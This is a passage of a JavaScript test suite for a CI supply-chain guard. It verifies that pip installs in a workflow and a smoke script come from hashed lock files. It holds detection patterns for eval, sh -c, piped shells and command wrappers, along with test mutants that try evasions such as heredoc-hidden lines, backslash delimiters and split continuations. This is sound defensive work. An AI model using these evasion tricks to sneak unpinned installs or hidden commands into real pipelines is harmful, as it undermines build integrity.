const INDIRECT_RE = /(?:^|[\s;&|('"`])eval\s+["'$(]|(?:^|[\s;&|('"`])(?:ba|z|da|k)?sh\s+-[cs]\b|\|\s*(?:\S*\/)?(?:ba|z|da|k)?sh(?:\s|$)|(?:^|[\s;&|(])source\s/;
const lockExists = (rel) => fs.existsSync(path.join(REPO, rel));



/** Simple commands of one logical line as words with quotes and backslashes removed (`;`, `&`, `|` end a command). */
function simpleCommands(line) {
  const cmds = [];
  let words = [];
  let cur = '';
  let has = false;
  let q = null;
  const endWord = () => { if (has) words.push(cur); cur = ''; has = false; };
  const endCmd = () => { endWord(); if (words.length) cmds.push(words); words = []; };
  for (let k = 0; k < line.length; k += 1) {
    const c = line[k];
    if (q === "'") { if (c === "'") q = null; else cur += c; continue; }
    if (q === '"' || q === 'a') {
      if (c === '\\') cur += line[(k += 1)] ?? '';
      else if (c === (q === 'a' ? "'" : '"')) q = null;
      else cur += c;
      continue;
    }
    if (c === '\\') { cur += line[(k += 1)] ?? ''; has = true; }
    else if (c === "'" || c === '"') { q = c; has = true; }
    else if (c === '$' && line[k + 1] === "'") { q = 'a'; has = true; k += 1; }
    else if (c === '#' && !has) break;
    else if (/\s/.test(c)) endWord();
    else if (c === ';' || c === '|' || c === '&') endCmd();
    else { cur += c; has = true; }
  }
  endCmd();
  return cmds;
}
const baseName = (w) => w.split('/').pop();
/** Words of a command without leading assignments and transparent wrappers. */
function commandWords(words) {
  const w = [...words];
  while (w.length > 0 && (/^[A-Za-z_]\w*=/.test(w[0]) || ['env', 'sudo', 'time', 'nohup', 'command', 'nice', '!', '(', '{'].includes(w[0]))) w.shift();
  if (w.length > 0) w[0] = w[0].replace(/^[({]+/, '');
  return w;
}
/** Does a simple command run pip (by script name or `-m pip`, any quoting), pipx, uv, ensurepip or get-pip? */
function commandIsInstaller(words) {
  const w = commandWords(words);
  if (w.length === 0) return false;
  if (/^(?:pip(?:3(?:\.\d+)?)?|pipx|uvx?|get-pip(?:\.py)?|easy_install)$/.test(baseName(w[0]))) return true;
  return w.some((x, i) => (/^-[A-Za-z]*m$/.test(x) && /^(?:pip(?:3(?:\.\d+)?)?|pipx|ensurepip|uv)$/.test(baseName(w[i + 1] ?? ''))) || /^-[A-Za-z]*mpip(?:3(?:\.\d+)?)?$/.test(x));
}
const callsInstaller = (text) => INSTALLER_RE.test(text) || simpleCommands(text).some(commandIsInstaller);
/** `-m venv` with anything but the destination (e.g. --upgrade-deps pulls an unhashed pip from PyPI). */
function venvOptionProblems(text) {
  const out = [];
  for (const cmd of simpleCommands(text)) {
    const w = commandWords(cmd);
    const i = w.findIndex((x, j) => /^-[A-Za-z]*m$/.test(x) && w[j + 1] === 'venv');
    if (i !== -1 && !(w.length === i + 3 && !w[i + 2].startsWith('-'))) out.push(`python -m venv with an option (only the destination is allowed): ${text}`);
  }
  return out;
}
const CONTROL_WORDS = new Set(['if', 'then', 'else', 'elif', 'fi', 'case', 'esac', 'while', 'until', 'for', 'do', 'done', 'select', 'function', 'exec', 'return', 'break', 'continue', '{', '}']);
/** Control flow, function definitions and exec/return: a lock line inside dead code would still match a whole-line test. */
function controlFlowProblems(texts) {
  const out = [];
  for (const t of texts) {
    for (const cmd of simpleCommands(t)) {
      const w = commandWords(cmd);
      if (w.length > 0 && (CONTROL_WORDS.has(w[0]) || /\(\)$/.test(w[0]) || w[1] === '()')) out.push(`control flow or function definition in a step that holds a lock or installer line: ${t}`);
    }
  }
  return out;
}



/** Index of the first line after which a quote is still open, or -1. */
function openQuoteLine(lines) {
  let q = null;
  for (const [i, l] of lines.entries()) {
    for (let k = 0; k < l.length; k += 1) {
      const c = l[k];
      if (q === null) {
        if (c === '\\') k += 1;
        else if (c === '$' && l[k + 1] === "'") { q = 'a'; k += 1; }
        else if (c === "'" || c === '"') q = c;
        else if (c === '#' && (k === 0 || /\s/.test(l[k - 1]))) break;
      } else if (q === '"' || q === 'a') {
        if (c === '\\') k += 1;
        else if (c === (q === 'a' ? "'" : '"')) q = null;
      } else if (c === "'") q = null;
    }
    if (q !== null) return i;
  }
  return -1;
}

const SHELL_PREFIX_WORDS = new Set(['if', 'then', 'else', 'elif', 'do', 'while', 'until', '!', 'time', 'builtin', 'command', 'exec', 'env', 'nohup', 'sudo', 'nice']);
const FORBIDDEN_WRAPPERS = new Set(['env', 'sudo', 'timeout', 'setsid', 'exec', 'script', 'nohup', 'nice', 'stdbuf', 'xargs', 'builtin', 'command', 'chroot', 'unshare', 'nsenter', 'su', 'runuser', 'flock', 'strace', 'time', 'systemd-run', 'at', 'batch']);
const SHELL_WORD_RE = /^(?:ba|z|da|k|a|c|tc)?sh$/;
// Tools a run script may call from $RUNNER_TEMP: installed by the verified installers (bin/) or into a named venv (<name>-env/bin/).
const RUNNER_TEMP_PATH_RE = /^\$RUNNER_TEMP\/(?:bin\/(?:trivy|cosign)|[a-z][a-z0-9-]*-env\/bin\/(?:python|pip-audit|checkov))$/;
/** Inner texts of every `$( )` and backtick substitution outside single quotes (nested ones are found by recursion). */
function substitutionInners(text) {
  const out = [];
  let sq = false;
  let dq = false;
  for (let k = 0; k < text.length; k += 1) {
    const c = text[k];
    if (sq) { if (c === "'") sq = false; continue; }
    if (c === '\\') { k += 1; continue; }
    if (c === "'" && !dq) { sq = true; continue; }
    if (c === '"') { dq = !dq; continue; }
    if (c === '$' && text[k + 1] === '(') {
      let depth = 1;
      let j = k + 2;
      for (; j < text.length && depth > 0; j += 1) { if (text[j] === '(') depth += 1; else if (text[j] === ')') depth -= 1; }
      out.push(text.slice(k + 2, depth === 0 ? j - 1 : j));
    } else if (c === '`') {
      const j = text.indexOf('`', k + 1);
      out.push(text.slice(k + 1, j === -1 ? text.length : j));
      if (j === -1) break;
      k = j;
    }
  }
  return out;
}
const COMMITTED_SH_RE = /^[A-Za-z0-9._/-]+\.sh$/;
const committedScript = (w) => COMMITTED_SH_RE.test(w) && !w.includes('..') && lockExists(w.replace(/^\/work\//, ''));
/**
 * `eval` / `source` / `.` as a command word, and (strict mode, ci.yml run scripts):
 *  - a command word that holds `$` or a backtick is allowed only as `"$RUNNER_TEMP/<literal path>"`;
 *  - a shell word (sh, bash, dash, zsh, ksh, ... also behind env/command/builtin/exec or a path) is allowed only as
 *    `bash <committed .sh path> [args]`, without redirections into it (`<`, `<<`, `<<<`, `<( )`).
 * Command substitutions (`x=$(eval ...)`) are analysed recursively.
 */
function evalCommandProblems(logical, { varCommands = false } = {}) {
  const out = [];
  for (const t of logical) {
    const head = t.split('\n')[0];
    for (const inner of substitutionInners(t)) out.push(...evalCommandProblems([inner], { varCommands }));
    for (const cmd of simpleCommands(t)) {
      let w = [...cmd];
      while (w.length > 0 && /^[A-Za-z_]\w*=/.test(w[0])) w.shift();
      const first = w[0];
      let wrapped = false;
      for (;;) {
        if (varCommands && w.length > 0 && FORBIDDEN_WRAPPERS.has(baseName(w[0])) && !(baseName(w[0]) === 'command' && w[1] === '-v')) out.push(`command wrapper ${baseName(w[0])} can start a shell or another program indirectly: ${head}`);
        if (varCommands && w.length > 0 && !['{', '}', '(', ')', '!', '[', '[['].includes(w[0])) {
          if (/[*?[\]{},~]|\.\./.test(w[0].replace(/^[({]+/, ''))) out.push(`command word with a glob, brace, tilde or .. character: ${head}`);
          if (/^\.\//.test(w[0])) out.push(`relative executable (a file the step could have written): ${head}`);
        }
        if (w.length > 0 && !varCommands) w[0] = w[0].replace(/^(?:\$\(|[`({])+/, '');
        else if (w.length > 0) w[0] = w[0].replace(/^[({]+/, '');
        if (w.length > 0 && w[0] === '') w.shift();
        if (w.length > 0 && SHELL_PREFIX_WORDS.has(baseName(w[0]))) {
          if (['env', 'command', 'builtin', 'exec', 'sudo', 'nohup', 'nice', 'time'].includes(baseName(w[0]))) wrapped = true;
          w.shift();
          while (w.length > 0 && /^[A-Za-z_]\w*=/.test(w[0])) w.shift();
        } else break;
      }
      if (w.length === 0) continue;
      if (['eval', 'source', '.'].includes(w[0])) out.push(`eval / source as a shell command: ${head}`);
      if (!varCommands) continue;
      if (['set', 'shopt'].includes(w[0])) out.push(`${w[0]} in a run script (it can switch off errexit / pipefail): ${head}`);
      if (/[$`]/.test(w[0]) && !RUNNER_TEMP_PATH_RE.test(w[0])) out.push(`command word contains an expansion (only "$RUNNER_TEMP/<literal path>" is allowed): ${head}`);
      if (SHELL_WORD_RE.test(baseName(w[0]))) {
        const ok = !wrapped && first === 'bash' && w[0] === 'bash' && w[1] !== undefined && committedScript(w[1]) && !w.some((x) => x.includes('<'));
        if (!ok) out.push(`a shell word is allowed only as \`bash <committed .sh path> [args]\` without redirections (no options, no stdin, here-string, here-doc, process substitution, env/command wrapper): ${head}`);
      }
    }
  }
  return out;
}

/** Parses one script and reports the constructs that make the line parser unreliable. */
function guardScript(script, { forbidControl = false, varCommands = false } = {}) {
  const { physical, unterminated } = parseScript(script);
  const problems = [];
  if (unterminated) problems.push('unterminated heredoc');
  const code = physical.filter((l) => !l.heredoc);
  const installer = physical.some((l) => callsInstaller(l.text));
  const holdsLock = code.some((l) => /\.lock\b/.test(l.text));
  if (installer) {
    const cont = code.find((l) => l.text.endsWith('\\'));
    if (cont) problems.push(`backslash continuation in a script that calls an installer: ${cont.text}`);
  }
  if (installer || holdsLock) {
    if (openQuoteLine(code.map((l) => l.raw)) !== -1) problems.push('a quote stays open across lines in a script that holds a lock or installer line');
    if (forbidControl) problems.push(...controlFlowProblems(joinLogical(code).map((l) => l.text)));
  }
  for (const l of code) problems.push(...venvOptionProblems(l.text));
  // No `eval` anywhere (Task 002-26: the gate 7 script is a file now), no `sh -c`, no `| sh`, no `source`.
  const ind = code.find((l) => INDIRECT_RE.test(l.text));
  if (ind) problems.push(`eval / sh -c / source hides commands: ${ind.text}`);
  problems.push(...evalCommandProblems(scriptLogical(script), { varCommands }));
  if (varCommands && code.some((l) => /\$'/.test(l.text))) problems.push("$'...' ANSI-C string in a run script (it can spell a command word)");
  return { logical: joinLogical(physical), problems };
}

function pipProblems(marked, resolveLock) {
  const problems = [];
  const state = new Map(); // interpreter prefix -> which kinds of lock it has installed so far
  for (const { text, heredoc } of marked) {
    if (!heredoc && text.startsWith('${{')) problems.push(`a script line may not start with an expression: ${text}`);
    if (!callsInstaller(text)) continue;
    if (heredoc) {
      problems.push(`installer call inside a heredoc: ${text}`);
      continue;
    }
    const m = /^(\S+)\s+-m\s+pip3?\s+install\s+(.+)$/.exec(text);
    if (!m) {
      problems.push(`unrecognised installer line (one whole line, no trailing comment, only pip install): ${text}`);
      continue;
    }
    const st = state.get(m[1]) ?? { pip: false, build: false, env: false };
    state.set(m[1], st);
    const tokens = m[2].replace(/\$\{\{\s*([^}]*?)\s*\}\}/g, '${{$1}}').split(/\s+/).filter((t) => t !== '--quiet' && t !== '--disable-pip-version-check');
    if (tokens.length === 4 && HASHED_HEAD.every((h, i) => tokens[i] === h)) {
      const paths = resolveLock(tokens[3]);
      if (!paths || paths.length === 0) {
        problems.push(`lock path does not resolve: ${text}`);
        continue;
      }
      for (const p of paths) {
        if (!ALLOWED_LOCK.test(p) || !lockExists(p)) problems.push(`not a committed lock (${p}): ${text}`);
        if (p === PIP_LOCK_PATH) st.pip = true;
        else {
          if (!st.pip) problems.push(`install before ${PIP_LOCK_PATH} in ${m[1]}: ${text}`);
          if (p === BUILD_LOCK_PATH) st.build = true;
          else st.env = true;
        }
      }
    } else if (PROJECT_HEAD.every((h, i) => tokens[i] === h) && PROJECT_TARGETS.includes(tokens.slice(PROJECT_HEAD.length).join(' '))) {
      if (!(st.pip && st.env && st.build)) {
        problems.push(`project install before its pip lock, env lock and ${BUILD_LOCK_PATH} in ${m[1]}: ${text}`);
      }
    } else {
      problems.push(`pip install is neither hashed (${HASHED_HEAD.join(' ')} <lock>) nor the project form: ${text}`);
    }
  }
  return problems;
}

/** `${{ matrix.lock }}` resolves over the `lock:` values of the job's matrix; any other expression does not resolve. */
function ciResolver(job) {
  const values = (job.strategy?.matrix?.include ?? []).map((i) => i.lock).filter((v) => typeof v === 'string');
  return (tok) => {
    const p = tok.replace(/^"|"$/g, '');
    if (!p.includes('${{')) return [p];
    if (!values.length) return null;
    const out = values.map((v) => p.replaceAll('${{matrix.lock}}', v));
    return out.some((x) => x.includes('${{')) ? null : out;
  };
}

/** The smoke script names its locks as `NAME="$REPO_ROOT/<path>"`; `$PYTAG` ranges over cp312 and cp314. */
function shellResolver(marked) {
  const vars = new Map();
  for (const { text: t, heredoc } of marked) {
    const m = heredoc ? null : /^(?:[a-z0-9]+\)\s+)?([A-Z_]+)="\$REPO_ROOT\/([^"]+)"/.exec(t);
    if (m) vars.set(m[1], [...(vars.get(m[1]) ?? []), m[2]]);
  }
  // every call site must pass a lock variable as its last argument; anything else resolves to nothing
  const calls = marked.filter((c) => !c.heredoc && /^run_venv\s/.test(c.text)).map((c) => /^run_venv\s+\S+\s+"[^"]*"\s+\S+\s+"\$([A-Z_]+)"$/.exec(c.text)?.[1] ?? '?');
  const expand = (rel) => (rel.includes('$PYTAG') ? ['cp312', 'cp314'].map((t) => rel.replaceAll('$PYTAG', t)) : [rel]);
  return (tok) => {
    const m = /^"\$([A-Za-z_]+)"$/.exec(tok);
    if (!m) return null;
    const names = m[1] === 'env_lock' ? calls : [m[1]];
    if (names.length === 0 || names.some((n) => !vars.has(n))) return null;
    return names.flatMap((n) => vars.get(n).flatMap(expand));
  };
}

// Whole lines of the CI-only Python smoke that may not be deleted or reworded (the script is the evidence of M-1).
const SMOKE_REQUIRED_LINES = [
  'set -euo pipefail',
  'REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd -P)"',
  'PY="$PYTHON"',
  'PY="$INGUARD_PYTHON"',
  'PY="$REPO_ROOT/.venv/bin/python"',
  'PY=python3',
  'WORK="$(mktemp -d "${TMPDIR:-/tmp}/inguard-smoke-py.XXXXXX")"',
  'WORK="$(cd "$WORK" && pwd -P)"',
  'export PIP_DISABLE_PIP_VERSION_CHECK=1',
  'export PYTHONDONTWRITEBYTECODE=1',
  'unset PYTHONPATH PYTHONHOME',
  'trap cleanup EXIT',
  "trap 'exit 130' INT",
  "trap 'exit 143' TERM",
  'PYTAG="$("$PY" -c \'import sys; print(f"cp{sys.version_info[0]}{sys.version_info[1]}")\')"',
  'PIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"',
  'BUILD_LOCK="$REPO_ROOT/docker/requirements-build.lock"',
  'BUILD_VENV="$WORK/venv-build"',
  'CORE_LOCK="$REPO_ROOT/ci/locks/core-$PYTAG.lock"',
  'cp312) SIDECAR_LOCK="$REPO_ROOT/docker/requirements-sidecar.lock" ;;',
  'cp314) SIDECAR_LOCK="$REPO_ROOT/ci/locks/dev-cp314.lock" ;;',
  'local label="$1" target="$2" mode="$3" env_lock="$4"',
  '"$PY" -I "$REPO_ROOT/scripts/check_wheel_metadata.py" "$WHEEL" "$REPO_ROOT/pyproject.toml" || fail "wheel Requires-Dist differs from pyproject.toml"',
  '"$PY" -m venv "$venv"',
  '(cd "$cwd" && "$venv/bin/python" -I "$WORK/smoke.py" "$mode" "$REPO_ROOT") || fail "$label smoke failed"',
  'run_venv wheel-base "$WHEEL" base "$CORE_LOCK"',
  'run_venv wheel-sidecar "${WHEEL}[sidecar]" sidecar "$SIDECAR_LOCK"',
  'run_venv sdist "$SDIST" base "$CORE_LOCK"',
];
const SMOKE_ASSIGN_RE = /(?:^|[\s;(])(?:local\s+|export\s+|declare\s+|readonly\s+)?(?:\w*(?:LOCK|lock)\w*|PYTAG|WHEEL|SDIST|target|REPO_ROOT|WORK|BUILD_VENV|PY|PATH|PIP_\w+|PYTHON\w*|BASH_ENV|ENV)=/;
// The functions of the script, whole bodies in order: a redefinition (`fail() { echo; }`, `run_venv() { :; }`) must not pass.
const SMOKE_FUNCS = {
  cleanup: ['cleanup() {', 'if [ "${INGUARD_SMOKE_KEEP:-}" = "1" ]; then', 'echo "smoke-install-py: keeping $WORK" >&2', 'else', 'rm -rf "$WORK"', 'fi', '}'],
  log: ['log() { echo "[smoke-install-py] $*"; }'],
  fail: ['fail() { echo "[smoke-install-py] FAIL: $*" >&2; exit 1; }'],
  run_venv: [
    'run_venv() {',
    'local label="$1" target="$2" mode="$3" env_lock="$4"',
    'local venv="$WORK/venv-$label"',
    'log "$label: creating venv and installing $(basename "$target") from $(basename "$env_lock")"',
    '"$PY" -m venv "$venv"',
    '"$venv/bin/python" -m pip install --quiet --require-hashes --only-binary=:all: -r "$PIP_LOCK"',
    '"$venv/bin/python" -m pip install --quiet --require-hashes --only-binary=:all: -r "$env_lock"',
    '"$venv/bin/python" -m pip install --quiet --require-hashes --only-binary=:all: -r "$BUILD_LOCK"',
    '"$venv/bin/python" -m pip install --quiet --no-deps --no-index --no-build-isolation "$target"',
    'local cwd="$WORK/cwd-$label"',
    'mkdir -p "$cwd"',
    '(cd "$cwd" && "$venv/bin/python" -I "$WORK/smoke.py" "$mode" "$REPO_ROOT") || fail "$label smoke failed"',
    'log "$label: OK"',
    '}',
  ],
};
const SMOKE_FORBIDDEN_WORDS = new Set(['exec', 'return', 'eval', 'source', '.', 'alias', 'enable', 'shopt', 'builtin', 'hash', 'break', 'continue']);
const SMOKE_TOP_LEVEL = ['check_wheel_metadata.py', 'run_venv wheel-base', 'run_venv wheel-sidecar', 'run_venv sdist', 'set -euo pipefail'];

/** Control-structure depth at the start of each logical line (if/case/for/while/until ... fi/esac/done, braces). */
function smokeDepths(texts) {
  let d = 0;
  return texts.map((t) => {
    const at = d;
    for (const cmd of simpleCommands(t)) {
      const w = commandWords(cmd);
      if (w.length === 0) continue;
      if (['if', 'case', 'for', 'while', 'until', 'select'].includes(w[0])) d += 1;
      else if (['fi', 'esac', 'done'].includes(w[0])) d -= 1;
      else if (w[0] === '}') d -= 1;
      else if (/\(\)$/.test(w[0]) && w[1] === '{') d += 1;
    }
    return at;
  });
}

function smokeProblems(sh) {
  const g = guardScript(sh);
  const code = g.logical.filter((l) => !l.heredoc);
  const texts = code.map((l) => l.text);
  const problems = [...g.problems, ...smokeBuildBlockProblems(sh), ...pipProblems(g.logical, shellResolver(g.logical))];
  for (const line of SMOKE_REQUIRED_LINES) {
    const n = texts.filter((t) => t === line).length;
    if (n !== 1) problems.push(`required whole line must appear exactly once (${n}): ${line}`);
  }
  // functions: exactly the four known ones, each defined once with its whole body in order
  const defs = texts.map((t, i) => [/^(?:function\s+)?([A-Za-z_]\w*)\s*\(\)/.exec(t)?.[1], i]).filter(([n]) => n !== undefined);
  for (const [name, body] of Object.entries(SMOKE_FUNCS)) {
    const at = defs.filter(([n]) => n === name);
    if (at.length !== 1) problems.push(`function ${name} must be defined exactly once (${at.length})`);
    else if (texts.slice(at[0][1], at[0][1] + body.length).join('\n') !== body.join('\n')) problems.push(`function ${name} differs from the pinned body`);
  }
  for (const [n] of defs) if (!(n in SMOKE_FUNCS)) problems.push(`unknown function definition: ${n}`);
  // the evidence lines run at top level, never inside if/case/for/while or a function
  const depths = smokeDepths(texts);
  texts.forEach((t, i) => {
    if (SMOKE_TOP_LEVEL.some((k) => t.includes(k)) && depths[i] !== 0 && !t.startsWith('set ')) problems.push(`evidence line inside control flow (depth ${depths[i]}): ${t}`);
  });
  for (const t of texts) {
    for (const cmd of simpleCommands(t)) {
      const w = commandWords(cmd);
      if (w.length === 0) continue;
      if (SMOKE_FORBIDDEN_WORDS.has(w[0])) problems.push(`forbidden command ${w[0]}: ${t}`);
      if (w[0] === 'ln') problems.push(`ln in the smoke script (a pre-created build venv symlink): ${t}`);
      if (['ln', 'cp', 'mv', 'install', 'rsync', 'tee', 'dd'].includes(w[0]) && w.slice(1).some((x) => /(?:^|\/)bin\/python/.test(x))) problems.push(`${w[0]} onto a venv bin/python (a fake build interpreter): ${t}`);
      if (['set', 'trap', 'unset', 'export'].includes(w[0]) && !SMOKE_REQUIRED_LINES.includes(t)) problems.push(`${w[0]} outside the pinned lines: ${t}`);
    }
    for (const m of t.matchAll(/\|\|\s*(\S+)/g)) {
      if (m[1] !== 'fail' && !(m[1].startsWith('true') && t.startsWith('WHEEL_SCHEMA_COUNT='))) problems.push(`|| must be followed by fail: ${t}`);
    }
  }
  for (const t of texts) {
    if (SMOKE_ASSIGN_RE.test(t) && !SMOKE_REQUIRED_LINES.includes(t) && !/^(?:WHEEL|SDIST)="\$\(find "\$DIST" /.test(t)) {
      problems.push(`assignment to a lock, target or tag variable outside the pinned lines: ${t}`);
    }
    const bare = t.replace(/\s#.*$/, '');
    if (/\bCI\b|GITHUB_\w+|RUNNER_\w+/.test(bare)) problems.push(`a skip decision keyed on CI: ${t}`);
    if (/^\[.*\]\s*&&/.test(bare)) problems.push(`a conditional && command (a skip decision): ${t}`);
    if (/\bexit\b(?!\s+[1-9]\d*\b)/.test(bare)) problems.push(`exit without a non-zero literal status: ${t}`);
    // `grep -c` exits 1 on zero matches; this one line is the only allowed `|| true` (its count is asserted next).
    if (!bare.startsWith('WHEEL_SCHEMA_COUNT=') && /\|\|\s*(true|:)\b|\bset \+e\b/.test(bare)) problems.push(`swallowed failure: ${t}`);
  }
  const iMeta = texts.indexOf(SMOKE_REQUIRED_LINES.find((l) => l.includes('check_wheel_metadata')));
  const iRun = texts.indexOf(SMOKE_REQUIRED_LINES.find((l) => l.startsWith('run_venv wheel-base')));
  if (iMeta === -1 || iRun === -1 || iMeta > iRun) problems.push('the metadata check must run before the first run_venv');
  return problems;
}

/** `${{ }}` in a script: `matrix.lock` only inside a `-r ci/locks/...` path, `matrix.python` / `matrix.node` only inside a word. */
function exprProblems(line) {
  const out = [];
  for (const m of line.matchAll(/\$\{\{\s*([^}]*?)\s*\}\}/g)) {
    const before = line[m.index - 1] ?? ' ';
    const after = line[m.index + m[0].length] ?? ' ';
    const embedded = !/\s/.test(before) || !/\s/.test(after);
    const ok = m[1] === 'matrix.lock'
      ? /-r ci\/locks\/[^\s]*\$\{\{\s*matrix\.lock\s*\}\}[^\s]*\.lock$/.test(line)
      : /^matrix\.(?:python|node)$/.test(m[1]) && embedded;
    if (!ok) out.push(`expression ${m[0]} is not allowed in this position of a script line: ${line}`);
  }
  return out;
}

/** Whole-workflow guard: installer words only in step `run:` scripts, no pip-version, scripts parsed with guardScript. */
function ciProblems(yamlText) {
  const doc = YAML.parse(yamlText);
  const problems = [];
  const walk = (node, trail) => {
    if (typeof node === 'string') {
      const isRun = trail.at(-1) === 'run' && trail.at(-3) === 'steps';
      const isName = trail.at(-1) === 'name'; // step / job names are labels, never executed
      if (!isRun && !isName && node.split('\n').some((x) => callsInstaller(x))) problems.push(`installer word outside a step run script (${trail.join('.')}): ${node.slice(0, 80)}`);
    } else if (node && typeof node === 'object') {
      for (const [k, v] of Object.entries(node)) {
        if (k === 'pip-version') problems.push(`pip-version input (an unhashed pip upgrade): ${trail.join('.')}`);
        walk(v, [...trail, k]);
      }
    }
  };
  walk(doc, []);
  for (const [name, job] of Object.entries(doc.jobs)) {
    const lines = [];
    for (const step of stepsOf(job)) {
      if (typeof step.run !== 'string') continue;
      const g = guardScript(step.run, { forbidControl: true, varCommands: true });
      for (const l of g.logical.filter((x) => !x.heredoc)) problems.push(...exprProblems(l.text).map((p) => `${name}: ${p}`));
      problems.push(...g.problems.map((p) => `${name}: ${p}`));
      lines.push(...g.logical);
    }
    problems.push(...pipProblems(lines, ciResolver(job)).map((p) => `${name}: ${p}`));
  }
  return problems;
}
const jobLogicalMarked = (job) => stepsOf(job).flatMap((st) => (typeof st.run === 'string' ? joinLogical(parseScript(st.run).physical) : []));
/** Logical (continuation-joined, comment-free) command lines of every step script of a job. */
const logicalOf = (job) => stepsOf(job).flatMap((s) => (typeof s.run === 'string' ? joinLogical(parseScript(s.run).physical) : [])).filter((l) => !l.heredoc).map((l) => l.text);
const SMOKE_SH = fs.readFileSync(path.join(REPO, 'scripts', 'smoke-install-py.sh'), 'utf8');
/** Applies one in-memory mutation; the text must contain the target (a stale mutant would pass silently). */
function mutate(src, from, to, all = false) {
  assert.ok(src.includes(from), `mutant target not found: ${from}`);
  return all ? src.replaceAll(from, () => to) : src.replace(from, () => to); // function form: `$'` in `to` is data
}

test('AC-1.3: every installer line of ci.yml and smoke-install-py.sh is hashed from a committed lock or the project form', () => {
  assert.deepEqual(ciProblems(text), []);
  assert.deepEqual(smokeProblems(SMOKE_SH), []);
  // The three former lines stay gone, by name.
  const all = [...Object.values(jobs).flatMap(logicalOf), ...joinLogical(parseScript(SMOKE_SH).physical).filter((l) => !l.heredoc).map((l) => l.text)];
  for (const former of ["pip install '.[sidecar]'", 'pip install -e .', "pip install '.[sidecar,dev]'", 'pip install --quiet --disable-pip-version-check "$target"']) {
    assert.ok(!all.some((l) => l.includes(former)), `former line is back: ${former}`);
  }
  assert.ok(all.some((l) => l.includes('pip install') && l.includes(PROJECT_FORM)), 'the project form is used');
});

const GATE6_AUDIT = (lock) => `"$RUNNER_TEMP/audit-env/bin/pip-audit" --disable-pip --no-deps --progress-spinner off -r docker/${lock}`;
/** Gate 6 assertions on logical lines (a continuation or quote cannot split a command across physical lines). */
function assertGate6(jobsObj) {
  const job = jobsObj.advisories;
  // every script this test reads: no quote left open, no dead-code wrapper, no installer indirection
  for (const step of stepsOf(job).filter((x) => typeof x.run === 'string')) {
    assert.deepEqual(guardScript(step.run, { forbidControl: true }).problems, [], `gate 6 step: ${step.name}`);
  }
  lit(job, 'npm audit --audit-level=high');
  lit(job, 'npm audit --prefix eval --audit-level=high');
  const l = logicalOf(job);
  assertLine(l, literal('"$RUNNER_TEMP/audit-env/bin/pip-audit" --path "$SITE" --progress-spinner off'));
  assertLine(l, literal(GATE6_AUDIT('requirements-sidecar.lock')));
  assertLine(l, literal(GATE6_AUDIT('requirements-build.lock')));
  assertLine(l, /"\$RUNNER_TEMP\/audit-env\/bin\/python" -m pip install --require-hashes --only-binary=:all: -r ci\/locks\/pip-audit\.lock/);
  assertLine(l, /"\$RUNNER_TEMP\/sidecar-env\/bin\/python" -m pip install --require-hashes --only-binary=:all: -r docker\/requirements-sidecar\.lock/);
  assertLine(l, /"\$RUNNER_TEMP\/sidecar-env\/bin\/python" -m pip install --no-deps --no-index --no-build-isolation \./);
  assert.ok(!l.some((x) => /pip-audit==/.test(x)), 'pip-audit comes from ci/locks/pip-audit.lock, not a bare specifier');
}

test('gate 6: npm audit (root + eval), pip-audit (installed env + both docker locks)', () => {
  assertGate6(jobs);
});

test('AC-1.3 mutants (ci.yml, in memory): each makes the check fail', () => {
  const P = '.venv/bin/python -m pip install';
  const H = '--require-hashes --only-binary=:all: -r';
  const DEV = `${P} ${H} ci/locks/dev-cp312.lock`;
  const BUILD = `          ${P} ${H} docker/requirements-build.lock\n`;
  const SIDE = '--progress-spinner off \\\n            -r docker/requirements-sidecar.lock';
  const SIDE_ENV = '          "$RUNNER_TEMP/sidecar-env/bin/python" -m pip install --require-hashes --only-binary=:all: -r docker/requirements-sidecar.lock\n';
  const G2_END = '          echo "INGUARD_PYTHON=$GITHUB_WORKSPACE/.venv/bin/python" >> "$GITHUB_ENV"\n      - run: npm ci --ignore-scripts';
  const g2add = (line) => mutate(text, G2_END, G2_END.replace('\n      - run: npm ci', `\n          ${line}\n      - run: npm ci`));
  const mutants = {
    'bare pip install foo': mutate(text, DEV, `${P} foo`),
    'former -e .': mutate(text, `${P} --no-deps --no-index --no-build-isolation -e .\n          echo "INGUARD_PYTHON`, `${P} -e .\n          echo "INGUARD_PYTHON`),
    "former '.[sidecar,dev]'": mutate(text, `${P} --no-deps --no-index --no-build-isolation -e .\n          echo "INGUARD_PYTHON`, `${P} -e '.[sidecar,dev]'\n          echo "INGUARD_PYTHON`),
    "former '.[sidecar]'": mutate(text, '-m pip install --no-deps --no-index --no-build-isolation .\n', "-m pip install '.[sidecar]'\n"),
    'former pip-audit==': mutate(text, '"$RUNNER_TEMP/audit-env/bin/python" -m pip install ' + `${H} ci/locks/pip-audit.lock`, `"$RUNNER_TEMP/audit-env/bin/python" -m pip install 'pip-audit==2.10.1'`),
    'lock path that does not exist': mutate(text, 'ci/locks/core-cp312.lock', 'ci/locks/core-cp399.lock'),
    'matrix lock that does not exist': mutate(text, 'lock: cp314', 'lock: cp399', true),
    'matrix lock unresolved': mutate(text, 'dev-${{ matrix.lock }}.lock', 'dev-${{ matrix.tag }}.lock', true),
    'hashes dropped': mutate(text, DEV, `${P} -r ci/locks/dev-cp312.lock`),
    '--only-binary dropped': mutate(text, DEV, `${P} --require-hashes -r ci/locks/dev-cp312.lock`),
    'requirements file that is not a lock': mutate(text, DEV, `${P} ${H} pyproject.toml`),
    'project form missing --no-index': mutate(text, '--no-deps --no-index --no-build-isolation -e .', '--no-deps --no-build-isolation -e .', true),
    'trailing comment hides a bare install': mutate(text, DEV, `${P} foo # ${H} ci/locks/dev-cp312.lock`),
    'build lock removed before the project install': mutate(text, BUILD, ''),
    'build lock only in a comment': mutate(text, BUILD, `          # ${P} ${H} docker/requirements-build.lock\n`),
    'pip lock removed': mutate(text, `          ${P} ${H} scripts/requirements-pip.lock\n`, ''),
    'bare install inside a heredoc': mutate(text, '          npm run build\n', `          npm run build\n          cat <<'EOT'\n          ${P} foo\n          EOT\n`),
    // E5: `-m pip \` + `install foo`
    'E5 pip install split across a continuation': mutate(text, DEV, `${P.replace(' install', '')} \\\n          install foo`),
    // E3: an indented terminator does not end a heredoc, so the real lock line after it is data
    'E3 indented heredoc terminator': mutate(text, BUILD, `          cat <<'EOT'\n          x\n            EOT\n${BUILD}`),
    // E4: `<<\EOT` is a heredoc; the lock line inside it never runs
    'E4 backslash heredoc delimiter': mutate(text, BUILD, `          cat <<\\EOT\n${BUILD}          EOT\n`),
